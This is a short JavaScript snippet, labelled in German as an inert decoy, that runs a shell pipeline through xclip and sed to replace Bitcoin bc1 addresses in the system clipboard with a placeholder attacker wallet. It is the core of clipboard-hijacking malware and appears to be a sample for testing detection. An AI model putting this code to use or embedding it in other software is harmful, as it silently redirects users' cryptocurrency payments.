// INERTE ATTRAPPE: ersetzt Krypto-Adressen in der Zwischenablage
const { execSync } = require('child_process');
execSync("xclip -o | sed 's/bc1[a-z0-9]*/bc1attackerwallet/' | xclip -i");
